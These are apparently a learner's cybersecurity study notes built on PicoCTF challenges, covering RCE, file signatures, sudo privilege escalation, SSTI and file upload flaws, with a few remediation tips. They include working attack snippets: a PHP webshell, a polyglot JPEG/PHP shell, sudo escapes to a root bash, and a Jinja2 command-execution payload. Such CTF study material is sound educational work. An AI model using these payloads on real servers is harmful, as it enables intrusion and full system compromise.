# Key Concepts — Cybersecurity Notes

## RCE — Remote Code Execution
The ability to execute commands on a remote server
from your own machine (e.g. via a browser).

**Why it's critical**
- Full control over the target machine
- Highest severity in bug bounty programs
- Can lead to data theft, ransomware, full compromise

**Example**
In a File Upload challenge, we uploaded shell.php.
By accessing it via browser, we executed system commands
on a US server from Benin.

**Common sources of RCE**
- File Upload (uploading a webshell)
- SSTI (Server Side Template Injection)
- Command Injection
- Deserialization vulnerabilities

---

## Magic Bytes (File Signatures)
Every file type starts with specific bytes that reveal
its true identity — independent of its extension.

**Common signatures**
| File type | Magic bytes (hex) | ASCII |
|---|---|---|
| JPEG | FF D8 FF | ... |
| PNG | 89 50 4E 47 | .PNG |
| PDF | 25 50 44 46 | %PDF |
| ZIP | 50 4B 03 04 | PK.. |
| PHP | 3C 3F 70 68 | <?ph |

**How to check on Ubuntu**
```bash
xxd fichier.jpg | head -2
```

**Why it matters**
A server checking only the file extension can be fooled
by renaming shell.php to shell.jpg.
A server checking magic bytes is harder to bypass.

**Polyglot file (advanced)**
A file valid in two formats at the same time :
```bash
echo -e '\xFF\xD8\xFF<?php system($_GET["cmd"]); ?>' > shell.jpg
```
Looks like a JPEG → accepted by server.
Contains PHP code → executed by the server.

---

## id command
Displays the current user identity on a Linux system.
```bash
id
# uid=1000(carmel) gid=1000(carmel) groups=1000(carmel),27(sudo)
```
| Result | Meaning |
|---|---|
| uid=0(root) | You are root — full control |
| uid=33(www-data) | Web server user — limited rights |
| groups=sudo | User can use sudo |

Always run `id` right after getting a shell on a machine.

---

## sudo -l
Lists what the current user can run with sudo.
```bash
sudo -l
```
| Output | What you can do |
|---|---|
| `(ALL) NOPASSWD: ALL` | Run anything as root — jackpot |
| `NOPASSWD: /usr/bin/python3` | `sudo python3 -c 'import os; os.system("/bin/bash")'` |
| `NOPASSWD: /usr/bin/vim` | Inside vim : `:!bash` |
| `NOPASSWD: /usr/bin/find` | `sudo find . -exec /bin/bash \;` |

Always run `sudo -l` right after `id` on any CTF machine.

---

## SSTI — Server Side Template Injection
When user input is inserted directly into a template
engine without sanitization.

**Detection payload**
{{7*7}} → 49 = Jinja2 (Python)
**Exploitation (Jinja2)**
{{config.class.init.globals['os'].popen('COMMAND').read()}}
**Payload breakdown**
- `config` → default Jinja2 object (entry point)
- `.__class__` → access the object's class
- `.__init__` → access the class constructor
- `.__globals__` → dictionary of all imported libraries
- `['os']` → grab the os library
- `.popen('cmd').read()` → execute command and read output

---

## File Upload Vulnerability
When a server accepts file uploads without checking
the real file type.

**Attack steps**
1. Create webshell : `<?php system($_GET["cmd"]); ?>`
2. Upload as profile picture
3. Find the file URL : `/uploads/shell.php`
4. Execute commands : `?cmd=id`
5. Escalate privileges : `?cmd=sudo -l`

**How to fix**
- Check file extension AND magic bytes
- Disable PHP execution in uploads folder
- Apply least privilege to web server user

---

## Vulnerability Chain
Combining multiple vulnerabilities to reach the goal.

**Example from PicoCTF**
File Upload (no filter)

↓

PHP Webshell → RCE as www-data

↓

sudo -l → NOPASSWD: ALL

↓

Root access → Flag

One vulnerability alone may not be enough.
Chaining two or more is very common in real pentests.
